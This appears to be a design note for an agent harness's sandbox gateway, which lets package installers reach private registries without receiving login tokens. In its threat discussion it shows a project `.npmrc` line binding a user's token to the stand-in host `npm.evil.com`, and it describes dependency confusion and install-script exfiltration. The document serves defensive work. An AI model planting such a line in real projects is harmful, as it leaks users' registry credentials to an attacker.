---
title: Private registries and their logins
kind: concept
status: active
created: 2026-12-27
updated: 2026-12-28
related: [infrastructure_plugins_concept.md, shell_permissions_concept.md, closed_world_docker_concept.md, local_sandbox_allowlist_concept.md, registry_toolchain_isolation_concept.md]
---
# Private registries and their logins

Status: agreed on 2026-12-27 (Q1 to Q4 decided). Phases 1 and 2, the uv part of phase 3 and the gateway on Linux are done. Bun (phase 5), model cache (phase 6), and Cargo (phase 7) shipped in PRs #25 and #34. pip is not done; pnpm's store on Linux is open. **Updated/superseded parts (2026-12-28):** (1) hardcoded package-registry-only gateway host lists are now extended by user/governance `scope.yaml` (`network.hosts` / `network.deny_hosts`, PR #41) and generalized into the container egress broker in [closed_world_docker_concept.md](closed_world_docker_concept.md); (2) unscoped `hf download` outside the sandbox is superseded by `scope.yaml` (`services.huggingface`, PR #41); (3) toolchain preparation moves out of sandbox core per [registry_toolchain_isolation_concept.md](registry_toolchain_isolation_concept.md).

## The problem

Installers run in the sandbox with the network on and every login hidden, so a registry that needs a token fails. The alternatives today
are both worse: the user approves the line, and it runs outside the sandbox with every login; or, for `hf download`, a plugin
lets it run outside. Handing the token to the sandboxed command is no solution either: `npm ci` runs install scripts, pnpm
loads `.pnpmfile.cjs`, and a source distribution runs its build. With the network on, that code could send the token anywhere.

## Proposal in short

**The command gets a route to the registry, not the login.** The harness runs a small gateway outside the sandbox, on
localhost. A sandboxed command reaches the gateway and nothing else. For each request the gateway

1. refuses a host that is not on the list of this session;
2. removes any login the client sent, and adds the one that belongs to this host, if there is one;
3. lets through GET and HEAD, and only those other requests that a plugin lists (`npm audit` is a POST);
4. passes redirects back, so the login never follows one to a storage host.

This is a third kind of access next to `network`: **`registries`**. Installers and lookups (`npm view`, `npm audit`)
get it instead of the open network, which also makes them safer than now for public packages.

## How it is general

The gateway knows hosts and headers, not tools. What differs per tool is data, in the plugin format of
[infrastructure_plugins_concept.md](infrastructure_plugins_concept.md):

| | npm, pnpm, bun | uv, pip | hf |
|---|---|---|---|
| Public hosts | `registry.npmjs.org` | `pypi.org`, `files.pythonhosted.org` | `huggingface.co`, its storage hosts |
| Where a login is | `//HOST/:_authToken` in `.npmrc`; for bun also `bunfig.toml`, `BUN_CONFIG_TOKEN` | URL, netrc, `UV_INDEX_<NAME>_USERNAME`/`_PASSWORD`, uv's store, keyring | token file, `HF_TOKEN` |
| Header | Bearer or Basic | Basic | Bearer |
| Settings that are not secret | `@scope:registry=` | index names and URLs | `HF_ENDPOINT` |
| Requests besides GET | audit | none | to be listed |

A new registry (cargo, a Go proxy, Artifactory) is a new entry. A company's registry is not a plugin but a binding of the user: this
host, this login. A login that has to be renewed (CodeArtifact, Artifact Registry) is a command that the harness runs outside, and
belongs to phase 3 of the plugins proposal.

**Why a proxy that opens TLS, and not only other base URLs.** Every tool takes a base URL (`npm_config_registry`, `UV_DEFAULT_INDEX`,
`HF_ENDPOINT`), which would need no certificate. But lockfiles hold absolute URLs: `uv.lock` names `files.pythonhosted.org`,
`package-lock.json` the registry of each package. `HTTPS_PROXY` covers those. The certificate authority is made per session, its key
stays in the harness, and only sandboxed commands are told to trust it. Base URLs remain the fallback for a tool that does not take it.

## Configuration files with a login in them

The user's concern (2026-12-27): with `pip.conf` or `.npmrc` hidden, the rest of the file is missing too. Rules:

1. **The content decides, not the name.** A file without a literal secret stays readable. `_authToken=${NPM_TOKEN}` is not one.
   That covers most `.npmrc` files that are committed, and most `pip.conf`.
2. **A file with a secret stays hidden, and the command gets a cleaned copy.** The harness writes it to the sandbox's temporary directory
   when the command starts, without the login, and a variable in the environment of that command names it.
   The gateway adds the login.
3. **The real file is never changed, moved or put back.** So there is no moment in which it is wrong, two commands at once do not
   disturb each other, and a crash leaves nothing to repair. The command cannot write the copy.
4. **A file that cannot be parsed stops the command with a message** that names it. Never go on without the settings.

Tried with the real files unreadable, by which registry was asked:

| | nothing done | with the copy |
|---|---|---|
| npm, home `.npmrc` | public one, silently | right one, `npm_config_userconfig` |
| npm and pnpm, project `.npmrc` | public one, silently | right one, `npm_config_userconfig` |
| pip, `pip.conf` | public one, silently | right one, `PIP_CONFIG_FILE` |
| uv, `uv.toml` | none | right one, `UV_CONFIG_FILE` |

Remaining differences from the real file:

- A command that writes its configuration (`npm config set`) fails in the sandbox and is asked for.
- Home and project file become one copy, so the merge has to keep the order in which the tool reads them.
- `UV_CONFIG_FILE` hides the `[tool.uv]` section of a project's `pyproject.toml` (tried), so the copy for uv holds both.

## What was tried

Sandbox as for `npm test` (localhost only, no network), stand-in private registry that answers 401 without its token:

| Command | Result |
|---|---|
| `npm view next`, public | works |
| `npm ci` with a private package in the lockfile | works, login added by the gateway |
| `npm view @corp/x`, `pnpm add @corp/x`, scope given by a config without the token | works |
| `uv sync`, `uv sync --frozen` | works once the sandbox allows the service `com.apple.SystemConfiguration.configd`; without it uv panics |
| `hf download` of a public file | works with `HF_HUB_DISABLE_XET=1` and `us.aws.cdn.hf.co` listed; the Xet client did not accept the certificate |
| `pip download` | **fails**: pip checks certificates with macOS, whose service is closed. To try: its older certificate option, or a base URL |
| `curl https://example.com`; the same past the proxy; a name lookup | refused; no route; no route |

A login was only tried for npm and pnpm, not for uv or hf.

Two findings that matter whatever is decided:

- **A hidden `.npmrc` can send a private name to the public registry.** With `@corp:registry=` in the hidden file, `npm view @corp/x` asked
  `registry.npmjs.org`. That tells a stranger the name, and for an install without a lockfile it is how dependency confusion works.
  So the settings that are not secret have to be passed on (section above).
- **Login files that are not on the credential list today:** uv's store (`~/.local/share/uv/credentials/`), `pip.conf`, pnpm's own
  `rc` and `auth.ini`, `~/.yarnrc.yml`, `~/.config/uv/uv.toml`.

## Limits

- Code that runs during an install can use the route: read private packages the login can read, and put data into a request to a listed
  host. It cannot get the token or reach another host.
- The gateway sees the traffic in the clear and holds logins, so it must not log headers, and the trace gets only host, method and result.
- Other programs on this machine could use the port. The address therefore holds a password made per session.
- Tools that bring their own certificates or ignore `HTTPS_PROXY` do not work and need an entry of their own.
- `git+ssh` dependencies are not covered. Git over HTTPS could be, later.
- Publishing is not covered: it stays a question, and runs outside.

## Questions

### Q1: Gateway, or the login of one registry in the sandbox [done]

Decided by the user on 2026-12-27: the gateway. The other way (an environment variable with one token) is much less work, but any install script can
then send that token away, unless the network is limited to listed hosts, which needs most of the gateway anyway.

### Q2: Which file may bind a login to a host [done]

Example. `~/.npmrc` says `//npm.corp.com/:_authToken=abc`: the user wrote that, so the gateway sends `abc` to `npm.corp.com`. Now
a project's `.npmrc`, from a cloned repository or edited by the agent, says `//npm.evil.com/:_authToken=${CORP_TOKEN}`, and `CORP_TOKEN` is set in the
user's shell. npm would send the token to `npm.evil.com`. The harness cannot tell this from a project that rightly says
`//npm.corp.com/:_authToken=${CORP_TOKEN}`, the usual form in a team's repository.

Decided by the user on 2026-12-27: what the home directory says counts at once. For a project file the user is asked once, "Send `CORP_TOKEN` to `npm.corp.com`
for this project?", and the answer is kept in a file outside the workspace. Another host or another variable is a new question.

### Q3: Which hosts are open without a question [done]

Decided by the user on 2026-12-27: the public hosts of the plugins and those bound under Q2.

### Q4: What happens to installers that need another host [done]

Decided by the user on 2026-12-27: common trusted domains are open, and any other host is asked for by name. The list is part of the policy
and names hosts exactly, such as `github.com`, `release-assets.githubusercontent.com`, `nodejs.org`. They get GET and HEAD, and no login. Storage where
anybody can rent a name (`*.amazonaws.com`, `*.cloudfront.net`) is not on it, since its owner can read what a request says.

## Phases

### Phase 1: close the gaps [done]

- [x] the login files named above on the credential list, while a login is written out in them
- [x] files without a literal secret stay readable; cleaned copies of the others for npm, pnpm, pip and uv

### Phase 2: gateway for npm and pnpm [done]

- [x] gateway with host list, methods, logins and a password; a question for other hosts and for logins that a project names
- [x] access `registries` in place of `network` for installers, with `npm view` and the audits
- [x] tests with a stand-in registry: the token shows up neither in the environment, the files nor the trace

As built (2026-12-27): `permissions/registries.py` (reads settings), `runtime/registries.py` (copies and route of one command),
`runtime/gateway.py`, section `access.gateway` of `commands.yaml`, `tests/test_registries.py`. Tried with npm, pnpm, yarn 1 and uv against a stand-in
registry with TLS, and with the public ones.

- **Hosts are in `commands.yaml`, not in a plugin:** npm and uv are programs of the core tables, which a plugin cannot describe.
- **A route is for one command.** Its password is in a file that only this command can read, and ends with it.
- **A variable with a login** (`CORP_TOKEN`) has the value `held-by-the-harness` in a command with a route.
- **netrc and uv's store** hold logins for any purpose. One is only used for a host that a setting of the user names as registry, or that the user allowed.
- **A public registry with a login in a project file** is asked without it first; the question comes only if the answer is 401, 403 or 404.
- **Two project files of npm with a login that contradict each other** stop the command, since one copy cannot be both.
- **Project settings of uv that differ between directories** stop uv, and only uv, if a login is in one of uv's files. Relative paths in uv's settings are not adjusted in the copy (not tried).
- **A settings file that gets a login during a session** is hidden from the next session on.
- **A company's proxy and certificates** are taken from the environment and the `cafile` of `~/.npmrc`; not tried with a real one.
- **With the network allowed as well** a command runs without the gateway, and so without logins.
- **Yarn 1 stops at a project `.npmrc` with a login written out in it** (`EPERM`, `EACCES`): it does not skip a file that it cannot read. It asks no other registry.
- Berry (yarn 2 and later) is not supported: a `.yarnrc.yml` with a token is hidden, and nothing replaces it.

Built with it, for fewer questions about lookups:

- **pnpm in the sandbox** used to fetch its latest version, since corepack found an empty cache. It now sees what is installed.
- **`echo "x=$?"`** counted as setting a variable; the parse tree decides now.
- **A script that was accepted as a read** may stand next to an installer.
- `node -v`, `npm -v` and `npm ls` are reads. `pnpm ls` and `why` are runners, since pnpm loads `.pnpmfile.cjs` for them.

### Phase 3: uv, pip and hf [doing]

- [x] uv, with logins from `uv.toml`, `UV_INDEX_<NAME>_PASSWORD`, addresses in variables, netrc and its store
- [ ] pip as an installer, and its check of certificates
- [ ] [dropped] `hf download` moves into the sandbox; Xet

**`hf download` stays outside**, decided by the user on 2026-12-27: it runs no code from what it downloads, so the reason for the gateway does not apply, and
outside Xet works. The plugin `hf` already does this, with fixed arguments and `--local-dir` only in the workspace or below `/tmp`.
Tried before that, in the sandbox with `hf` 2.5.0 on macOS: with `huggingface.co` as a registry and `us.aws.cdn.hf.co` for downloads, files of a gated model
arrive with the login added by the gateway, and without it the answer is 401. With Xet on it hangs, since it keeps trying `cas-server.xethub.hf.co`.

### Phase 4: Linux [open]

- [x] the gateway through a Unix socket and a small forwarder inside, since `bwrap` gives a command a loopback of its own
- [ ] [open] `pnpm install` cannot write its store in `~/.local/share/pnpm`

As built (2026-12-27): `runtime/forwarder.py`, `Gateway.open(route, directory)`. The network of the command stays off.

- **The socket is in the directory of the one command** (`prepared`), which no other command sees. The forwarder runs with the Python of the harness,
  listens on port 61234 of the sandbox's loopback, and then becomes the command, which so keeps its exit code and has no child it did not start.
- **No password in the address:** the npm that Debian and Ubuntu package (9.2.0) leaves it out and got a 407. The socket says whose connection it is.
- **A registry on `localhost`** (Verdaccio) is outside the sandbox, so it is asked through the gateway, if a file in the home directory names it.
- **Closed as well with a route:** the logins of other tools, as with the network on.
- **Cost:** about 40 ms for each command with a route, for the start of Python.
- **pnpm's store** (the open item): the sandbox does not let pnpm write there, and pnpm stops, with the open network as well. On macOS it takes another
  store. A store in the sandbox's cache works, but pnpm wants to rebuild a `node_modules` that was made with another one.
- **Landlock is not used:** its rules for the network name ports and not addresses, so the port of the gateway would be open on every host.

Tried with the test suite and with npm and uv: Ubuntu 26.04 (kernel 7.0, `bwrap` 0.11.1, AppArmor's restriction on), and containers of 22.04 (`bwrap` 0.6.1,
npm 8.5.1) and 24.04 (0.9.0, npm 9.2.0) on the same kernel. Yarn 1, and pnpm with another store, on 26.04. Not tried: the kernels
of 22.04 (5.15) and 24.04 (6.8). Nothing used here is newer than those.

### Phase 5: bun [done]

- [x] `bunfig.toml` and `~/.bunfig.toml` on the credential list, while a login is written out in them; their logins, and `BUN_CONFIG_TOKEN`, in the gateway
- [x] bun gets its settings without the logins
- [x] `bun install`, `ci`, `audit`, `outdated`, `info` with access `registries`; `bun test`, `bun run`, `bunx` as for npm

Before this, with a login in `.npmrc`, `bun install` asked the public registry for `@corp/x`, silently, and a token in `bunfig.toml` could be read in the sandbox.
As built (2026-12-27), tried with bun 1.3.12 and 1.5.0; what the documentation does not say was found by trying:

- **Proxy and certificate** need nothing new: bun takes `HTTPS_PROXY` with its password, and `NODE_EXTRA_CA_CERTS` or `SSL_CERT_FILE`.
- **`BUN_OPTIONS=--config=FILE` names the copy.** `NPM_CONFIG_USERCONFIG` is ignored by 1.3.12, and `XDG_CONFIG_HOME` would move the settings of other tools too.
  The option replaces both `bunfig.toml`, so the copy holds what all of them and the `.npmrc` files say.
- **Only for a command with a route**, since the option also changes what `bun test` reads. The sections of the copy besides `[install]` are those of the first
  `bunfig.toml` of the project, so an install script that runs bun in another directory of a monorepo gets those.
- **`.npmrc` or `bunfig.toml`:** the first wins in 1.3.12, the second in 1.5.0. If they name different registries for a scope, or two directories of a project do, bun stops
  with a message; only bun, and only if a login or a certificate is involved.
- **A `cafile` of the user** makes 1.5.0 refuse the gateway's certificate, so then there is a copy too. One in the home directory is trusted by the gateway.
- **`$NAME` in a `bunfig.toml`** is asked for like `${NAME}` in an `.npmrc`. If the variable is only in `.env`, which bun loads, the login is missing.
- **`BUN_CONFIG_TOKEN`** (or `NPM_CONFIG_TOKEN`) goes to the default registry. If a project's file names that one, the user is asked first.
- **`bun info` of 1.3.12** misreads its arguments if `BUN_OPTIONS` is set, so with a copy it fails. `bun pm view` works, and so do both in 1.5.0.
- **Other settings in a hidden `.npmrc`** (`save-exact`) do not reach 1.3.12.
- **`bun run`** takes files and code as well as scripts: `-e`, standard input, an address, and paths outside the project are asked for.

### Phase 6: Python code that uses models and datasets [done]

- [x] code in the sandbox finds what `hf download` got outside

Raised by the user on 2026-12-27. Unlike `hf download` this is any code, also from the model (`trust_remote_code`), so it stays in the sandbox, and without the login.
As built (2026-12-27, `_model_cache` in `runtime/sandbox.py`), for commands without the network:

- **`HF_HUB_CACHE` names the user's cache,** which can be read and not written. Before, `huggingface_hub` looked in the empty cache of the sandbox.
- **`HF_HUB_OFFLINE=1`,** since otherwise a model that is there is still looked up in the network: loading one took over 90 seconds, now 2.5.
- **With the network** neither is set: a download needs a cache that can be written, so it goes to that of the sandbox, and is gone after the session.
- **What the user has set** (`HF_HOME`, `HF_HUB_CACHE`, `HF_HUB_OFFLINE`, `HF_ENDPOINT`) stays.
- **A model that is missing** counts as a lack of the network, so the user can be asked, and the agent is told about `hf download`.
- **`load_dataset("NAME")` does not work offline** with a dataset that was only downloaded; that is how `datasets` is made. `load_dataset(snapshot_download(NAME, repo_type="dataset"))` does,
  and the agent is told. The cache of `datasets` stays that of the sandbox, since it writes what it converts.
- **Tests of a project that replace the HTTP calls to the hub** may fail in offline mode, and then lead to the question about the network.
  Patched functions and a client factory of their own work (tried); libraries that intercept the default client were not tried.

Tried with `transformers` and `datasets` on macOS and Ubuntu 26.04, with a tiny model and a tiny dataset. On Ubuntu also as a session of the harness with a
scripted model, in `accept_edits`: `hf download` of SmolLM2-135M-Instruct (1.8 GB with all its files) outside, then `pytest` in the sandbox, which generated text with it.
There was no question, and the tests could not write to the cache.

### Phase 7: Cargo [done]

A `cargo build` that needed a new package failed in the sandbox, and the user was asked for the whole network. A yes would not have helped: Cargo
unpacks what it downloads in `~/.cargo`, which cannot be written.

As built (2026-12-27): `runtime/cargo.py`, `access.packages` in `commands.yaml`, tests in `tests/test_cargo.py` and `tests/test_access_runtime.py`.

- **Two attempts.** A build starts without a route and with the user's `~/.cargo`. If a package is missing it fails before it compiles anything, and
  runs again with the route. `cargo build`, `check`, `clippy`, `doc`, `fetch`, `tree` and `metadata` get it without a question, as `npm ci` does: the code they
  run is build scripts and macros. `cargo test`, `run` and `bench` run the project itself, so they ask, as the build of Gradle does.
  `cargo add` and `cargo update` ask as `uv pip install` does.
- **A step of its own for downloads** (asked for by the user on 2026-12-27). Cargo does not check unpacked sources again, so a build script that could write to
  `~/.cargo` could change later builds outside the sandbox. `cargo fetch` runs no code of packages, so before the second attempt the harness runs it in a
  sandbox that may write to `registry` and `git` there. The build then runs with `~/.cargo` closed.
- **What the project cannot do to that step.** It runs in `/`, so Cargo and rustup do not see `.cargo/config.toml` and `rust-toolchain.toml`, which can name
  programs; only the name of a toolchain is taken over. Programs come from no directory that the agent can write. The project is read-only,
  since a link in it could lead to `~/.cargo`. If `Cargo.lock` lacks something, an ordinary sandboxed `cargo update --workspace` completes it first.
- **Last resort.** If a package is still missing (a source or target that the step does not know), the session gets a home of its own in `$TMPDIR/cargo`:
  links to the user's crates, a copy of the sparse index, no `credentials.toml`. It is not the rule because Cargo compiles a dependency again when the
  path of its source changes, which costs minutes in a large project, and again for the user's next build in a terminal.
- **Hosts:** `index.crates.io` and `static.crates.io`, which never get a login, and `api.github.com`, which Cargo asks for the newest commit of a git
  dependency. Any other host is asked for by name.

Tried with the real Cargo on Linux (1.100, `bwrap`) and macOS (1.93): a build with everything in `~/.cargo` compiles nothing again; new packages, also those that
`cargo add x && cargo build` adds, come through the gateway into `~/.cargo`, and only they are compiled; tests and a build in a terminal after that compile
no dependency again; a dependency from GitHub works. With settings and a toolchain of the project that name programs, `cargo fetch` from `/` started none of
them, while the same command in the project's directory did.

With the user's read-only home Cargo can warn that it `failed to save last-use data`; that is harmless.

Limits: logins for private Cargo registries, and toolchains that rustup would download, are not covered. Cargo behind another tool (`npm run tauri build`)
gets no step of its own, since the harness does not know the project; packages that are already there are found.

### Later [parked]

- Logins that expire, git over HTTPS with a login, cargo and Go
- [ ] [parked] Hugging Face through the gateway for Python code, where "download first" (phase 6) is not enough: the hosts named in phase 3, the login for
  `huggingface.co`, and `HF_HUB_DISABLE_XET=1`. Any script could then read what the login can read, so it needs a question. Not tried with `transformers` or `datasets`.

## Acceptance

On 2026-12-27 the real tools ran in the sandbox against a stand-in private registry with TLS that answers 401 without its login, and against the public ones. On
macOS (npm 10.9.4, pnpm 10.33.0, yarn 1.22.22, bun 1.3.12 and 1.5.0, uv 0.9.7) and Ubuntu 26.04 (npm 9.2.0, the same pnpm, yarn and bun). The test suite passed on both.

- **Logins:** `~/.npmrc`; a project's `.npmrc` with the login or with a variable, refused before and accepted after the answer; for bun the same with `bunfig.toml`;
  for uv `uv.toml`, `UV_INDEX_CORP_PASSWORD`, an address in `UV_INDEX`, netrc and its store. Also a second install from the lockfile.
- **In each case** the public registry was not asked in place of the private one, and the token was not in the output or in any file left in the workspace. The private npm package
  has an install script that writes down its environment and the settings files.
- **Lookups:** `view` of a private and a public package, `audit` of a public one, for npm, pnpm and bun.
- **Files:** all eleven kinds of login file hidden with and without a route, and readable (five tried) without a literal login; pip reads its copy.
- **Failed:** `bun info` of 1.3.12 with a copy, and yarn 1 with a login in a project's `.npmrc`; both are described above.
- **Not tried:** a real company's registry, proxy or certificates; the kernels of Ubuntu 22.04 and 24.04.
